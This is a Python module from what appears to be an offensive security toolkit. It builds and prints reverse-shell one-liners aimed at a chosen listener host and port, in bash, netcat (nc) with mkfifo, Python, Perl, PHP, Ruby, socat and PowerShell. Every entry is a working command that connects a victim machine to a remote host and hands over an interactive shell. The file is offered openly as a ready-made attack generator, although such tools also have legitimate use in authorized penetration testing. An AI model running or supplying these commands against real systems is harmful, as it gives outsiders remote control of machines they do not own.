"""Reverse-shell one-liner generator for common targets."""
from __future__ import annotations

from . import ui
from .ui import C


def generate(lhost: str, lport: int) -> dict[str, str]:
    h, p = lhost, lport
    return {
        "bash -i": f"bash -i >& /dev/tcp/{h}/{p} 0>&1",
        "bash 5": f"bash -c 'exec 5<>/dev/tcp/{h}/{p};cat <&5|sh >&5 2>&5'",
        "sh -i": f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {h} {p} >/tmp/f",
        "nc -e": f"nc {h} {p} -e /bin/bash",
        "nc mkfifo": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {h} {p} >/tmp/f",
        "python3": (f"python3 -c 'import socket,subprocess,os,pty;"
                    f"s=socket.socket();s.connect((\"{h}\",{p}));"
                    f"[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/bash\")'"),
        "perl": (f"perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,"
                 f"SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,"
                 f"inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");"
                 f"open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"),
        "php": (f"php -r '$s=fsockopen(\"{h}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
        "ruby": (f"ruby -rsocket -e'f=TCPSocket.open(\"{h}\",{p}).to_i;"
                 f"exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"),
        "socat": f"socat TCP:{h}:{p} EXEC:'bash -li',pty,stderr,setsid,sigint,sane",
        "powershell": (f"powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient("
                       f"'{h}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
                       f"while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;"
                       f"$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                       f"$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';"
                       f"$sb=([text.encoding]::ASCII).GetBytes($r2);"
                       f"$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()\""),
    }


def print_payloads(lhost: str, lport: int) -> None:
    ui.plain(f"\n{C.BOLD}reverse shells -> {lhost}:{lport}{C.RESET}")
    ui.plain(f"{C.GREY}{'-' * 60}{C.RESET}")
    for name, line in generate(lhost, lport).items():
        ui.plain(f"{C.CYAN}{name:<12}{C.RESET} {line}")
    ui.plain(f"{C.GREY}{'-' * 60}{C.RESET}")
    ui.plain(f"{C.DIM}listener: start one with  listen {lport}{C.RESET}\n")
